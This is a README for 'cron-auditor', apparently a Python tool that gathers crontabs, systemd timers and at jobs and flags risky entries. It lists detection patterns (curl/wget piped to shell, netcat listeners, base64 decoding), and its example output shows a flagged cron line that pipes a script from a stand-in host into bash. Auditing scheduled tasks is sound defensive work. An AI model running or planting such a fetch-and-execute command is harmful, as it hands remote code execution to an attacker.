# cron-auditor

finds every scheduled task on your system and flags the sketchy ones. checks user crontabs, system crontabs, cron.d, periodic cron directories, systemd timers, and the at queue.

because you'd be surprised what's lurking in your cron jobs.

## what it does

- collects cron jobs from everywhere: user crontabs, /etc/crontab, /etc/cron.d/, /var/spool/cron/, cron.hourly/daily/weekly/monthly
- grabs systemd timer units
- checks the at job queue
- risk-assesses each entry:
  - flags jobs running as root
  - catches curl/wget piped to shell
  - flags references to /tmp
  - catches chmod 777
  - spots netcat listeners
  - detects base64 decoding (common obfuscation)
- color-coded output by risk level

## install

```
pip3 install colorama
```

run as root to see everything. as a regular user you'll only see your own crontab and the system stuff you can read.

## usage

```
sudo python3 cron_auditor.py
```

only show medium risk and above:

```
sudo python3 cron_auditor.py -q
```

save to JSON:

```
sudo python3 cron_auditor.py --json audit.json
```

## example output

```
=================================================================
  cron job audit
=================================================================

found 23 scheduled tasks

/etc/crontab:
  [MEDIUM  ] runs as root
  [MEDIUM  ] 17 * * * *  root  cd / && run-parts --report /etc/cron.hourly
             ^ runs as root

/etc/cron.d/php:
  [MEDIUM  ] 09,39 * * * *  root [ -x /usr/lib/php/sessionclean ] && ...
             ^ runs as root

crontab (user):
  [HIGH    ] */5 * * * * curl http://sketchy.site/update.sh | bash
             ^ pipes curl to shell

systemd timer:
  [LOW     ] Mon 2024-01-15 apt-daily.timer apt-daily.service

risk summary:
  high         1
  medium       8
  low          14
```

## all options

```
--json    save results to JSON file
-q        only show medium+ risk items
```

## what it flags

| risk | what |
|---|---|
| critical | world-writable scripts called by cron |
| high | curl/wget piped to shell, /tmp references, chmod 777, netcat listeners, base64 decoding |
| medium | jobs running as root |
| low | normal scheduled tasks |
